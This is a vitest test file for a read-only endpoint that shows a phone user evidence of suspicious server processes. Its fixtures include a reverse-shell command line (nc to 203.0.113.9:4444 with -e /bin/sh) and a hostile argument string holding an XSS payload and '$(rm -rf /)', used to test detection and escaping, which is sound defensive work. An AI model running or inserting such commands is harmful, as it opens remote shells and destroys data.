import { MANAGE_METHODS } from '@runova/protocol';
import { describe, expect, it, vi } from 'vitest';
import { commandLine } from '../../../shared/deploy/processWatchValidation';
import type { ProcessNodeInfo } from '../../../shared/deploy/protocol/generated/Runova.ServerCore.Contracts';
import { FakeCore } from '../../../shared/deploy/testing/fakeCore';
import type { DeployProcessEvidenceInput } from '../../../shared/deployProcessWatchTypes';
import { type ManageProcessEvidenceDeps, processEvidenceMethods } from './processEvidenceMethods';
import { ManageError } from './session';

/**
 * Suspicious processes for a phone (T038): the open evidence with the snapshot tree of the newest,
 * for an Admin or the Owner only, since command lines can hold secrets. Read only: Kill, Stop and
 * Mark reviewed stay on the computer.
 */

const context = { phone: { key: 'k', name: 'Runova app', scopes: ['deploy' as const] } };
const NOW = Date.UTC(2026, 11, 9, 10, 0);

function deps(role = 'Admin') {
  let now = NOW;
  const core = new FakeCore(() => now);
  const fake = core.processWatch;
  const evidence = vi.fn(async ({ id, all }: DeployProcessEvidenceInput) =>
    fake.report({ ...(id ? { id } : {}), includeReviewed: all === true || id !== undefined }),
  );
  const all: ManageProcessEvidenceDeps = {
    access: vi.fn(async () => ({
      state: 'signed-in' as const,
      user: { userName: 'sam', roles: [role], twoFactorEnabled: false },
    })),
    processes: { evidence } as unknown as ManageProcessEvidenceDeps['processes'],
  };
  return {
    deps: all,
    fake,
    evidence,
    later: (ms: number) => {
      now += ms;
    },
  };
}

function call(d: ManageProcessEvidenceDeps, params: unknown) {
  const handler = processEvidenceMethods(d)['deploy.processEvidence'];
  if (!handler) throw new Error('no deploy.processEvidence');
  return handler(params, context) as Promise<PhoneReport>;
}

interface PhoneNode {
  pid: number;
  parentPid: number;
  name: string;
  user: string | null;
  cpu: number | null;
  commandLine: string;
  cutShort: boolean;
  reasons: string[];
  flagged: boolean;
  main: boolean;
  connections: string[];
}

interface PhoneItem {
  id: number;
  where: string | null;
  processName: string;
  pid: number;
  reasons: string[];
  firstSeen: number;
  lastSeen: number;
  occurrences: number;
  stillRunning: boolean;
  tree: { nodes: PhoneNode[]; truncated: boolean; problem: string | null; readAt: number } | null;
}

interface PhoneReport {
  openCount: number;
  problem: string | null;
  lastCheck: number | null;
  items: PhoneItem[];
}

async function refused(work: Promise<unknown>): Promise<ManageError> {
  const error = await work.then(
    () => null,
    (e: unknown) => e,
  );
  expect(error).toBeInstanceOf(ManageError);
  return error as ManageError;
}

describe('processEvidenceMethods', () => {
  it('names one read method in the protocol and no Kill, Stop or review', () => {
    const { deps: d } = deps();

    expect(Object.keys(processEvidenceMethods(d))).toEqual(['deploy.processEvidence']);
    expect(MANAGE_METHODS['deploy.processEvidence']).toEqual({ scope: 'deploy', risk: 'read' });
    expect(
      Object.keys(MANAGE_METHODS).filter((name) => /^deploy\..*(kill|process|review)/i.test(name)),
    ).toEqual(['deploy.processEvidence']);
  });

  it('gives an Admin the open evidence with its snapshot tree, as the computer shows it', async () => {
    const { deps: d, fake } = deps();
    const planted = fake.plantWebShell('shop-web-1');

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.openCount).toBe(1);
    expect(read.problem).toBeNull();
    expect(read.lastCheck).toBe(NOW);
    expect(read.items).toHaveLength(1);
    const [item] = read.items as [PhoneItem];
    expect(item).toMatchObject({
      id: planted.id,
      where: 'shop-web-1',
      processName: 'sh',
      pid: planted.pid,
      reasons: ['php-fpm started a shell', 'php-fpm started nc'],
      firstSeen: NOW,
      lastSeen: NOW,
      occurrences: 1,
      stillRunning: true,
    });
    const nodes = item.tree?.nodes ?? [];
    const shell = nodes.find((n) => n.name === 'sh');
    expect(shell).toMatchObject({
      pid: planted.pid,
      user: 'www-data',
      commandLine: "sh -c 'nc 203.0.113.9 4444 -e /bin/sh'",
      reasons: ['php-fpm started a shell'],
      flagged: true,
      main: false,
      connections: [],
    });
    const nc = nodes.find((n) => n.name === 'nc');
    expect(nc?.connections).toEqual(['172.18.0.3:41000 → 203.0.113.9:4444']);
    expect(nc?.parentPid).toBe(planted.pid);
    expect(nodes.some((n) => n.main && !n.flagged)).toBe(true);
    // Nothing a phone could act on: no start ticks, container ids or argv arrays.
    expect(JSON.stringify(read)).not.toMatch(/startTicks|containerId|argv/);
  });

  it('lets the Owner read it too', async () => {
    const { deps: d, fake } = deps('Owner');
    fake.plantWebShell('shop-web-1');

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items).toHaveLength(1);
  });

  it.each(['Operator', 'Viewer'])('refuses a %s before reading anything', async (role) => {
    const { deps: d, fake, evidence } = deps(role);
    fake.plantWebShell('shop-web-1');

    const error = await refused(call(d, { serverId: 'srv-1' }));

    expect(error.code).toBe('forbidden');
    expect(error.message).toBe(
      'Only an Admin or the Owner can see suspicious processes, since command lines can hold secrets.',
    );
    expect(evidence).not.toHaveBeenCalled();
  });

  it('refuses when nobody is signed in to the server', async () => {
    const { deps: d, evidence } = deps();
    d.access = vi.fn(async () => ({ state: 'needs-sign-in' as const }));

    const error = await refused(call(d, { serverId: 'srv-1' }));

    expect(error.code).toBe('forbidden');
    expect(evidence).not.toHaveBeenCalled();
  });

  it('leaves out what was already reviewed', async () => {
    const { deps: d, fake } = deps();
    const first = fake.plantWebShell('shop-web-1');
    fake.review({ ids: [first.id] });

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items).toEqual([]);
    expect(read.openCount).toBe(0);
  });

  it('reads the tree of the 5 newest only, newest first', async () => {
    const { deps: d, fake, evidence, later } = deps();
    const planted = [];
    for (let i = 0; i < 7; i++) {
      planted.push(fake.plantWebShell('shop-web-1'));
      later(60_000);
    }

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items.map((item) => item.id)).toEqual(planted.map((p) => p.id).reverse());
    expect(read.items.slice(0, 5).every((item) => item.tree !== null)).toBe(true);
    expect(read.items.slice(5).every((item) => item.tree === null)).toBe(true);
    const asked = evidence.mock.calls.map(([input]) => input.id).filter((id) => id !== undefined);
    expect(asked.sort()).toEqual(
      planted
        .slice(2)
        .map((p) => p.id)
        .sort(),
    );
  });

  it('says the host when the process ran outside any container', async () => {
    const { deps: d, fake } = deps();
    fake.plantWebShell('shop-web-1');
    const row = fake.evidence[0];
    if (!row) throw new Error('no evidence');
    row.resource = 'process:host';
    delete row.containerId;
    delete row.containerName;

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items[0]?.where).toBeNull();
  });

  it('turns a hostile command line into one quoted string and nothing else', async () => {
    const { deps: d, fake } = deps();
    fake.plantWebShell('shop-web-1');
    const argv = [
      'sh',
      '-c',
      `echo <img src=x onerror=alert(1)> $(rm -rf /) "it's"\nnext ‮\u0007 \u{1F600}`,
    ];
    const nodes = fake.evidence[0]?.snapshot?.nodes as ProcessNodeInfo[];
    const shell = nodes.find((n) => n.name === 'sh') as ProcessNodeInfo;
    shell.argv = argv;
    shell.argvTruncated = true;

    const read = await call(d, { serverId: 'srv-1' });

    const sent = read.items[0]?.tree?.nodes.find((n) => n.name === 'sh');
    expect(sent?.commandLine).toBe(commandLine(argv));
    expect(sent?.commandLine).toContain('<img src=x onerror=alert(1)>');
    expect(sent?.commandLine).toContain('\\n');
    expect(sent?.commandLine).not.toContain('\n');
    expect(sent?.cutShort).toBe(true);
  });

  it('keeps a tree to 300 processes', async () => {
    const { deps: d, fake } = deps();
    fake.plantWebShell('shop-web-1');
    const snapshot = fake.evidence[0]?.snapshot;
    if (!snapshot) throw new Error('no snapshot');
    const first = snapshot.nodes[0] as ProcessNodeInfo;
    for (let i = 0; i < 400; i++) snapshot.nodes.push({ ...first, pid: 90_000 + i });

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items[0]?.tree?.nodes).toHaveLength(300);
    expect(read.items[0]?.tree?.truncated).toBe(true);
  });

  it('still lists the evidence when one snapshot cannot be read', async () => {
    const { deps: d, fake, evidence } = deps();
    fake.plantWebShell('shop-web-1');
    const listed = evidence.getMockImplementation();
    evidence.mockImplementation(async (input) => {
      if (input.id !== undefined) throw new Error('The tunnel dropped.');
      return (listed as NonNullable<typeof listed>)(input);
    });

    const read = await call(d, { serverId: 'srv-1' });

    expect(read.items).toHaveLength(1);
    expect(read.items[0]?.tree).toBeNull();
  });

  it('turns a bad server id away and says what the core said', async () => {
    const { deps: d, evidence } = deps();

    expect((await refused(call(d, { serverId: '' }))).code).toBe('bad-params');
    evidence.mockRejectedValue(
      new Error('This server runs an older core that does not watch processes.'),
    );
    const failed = await refused(call(d, { serverId: 'srv-1' }));
    expect(failed.code).toBe('failed');
    expect(failed.message).toContain('older core');
  });
});
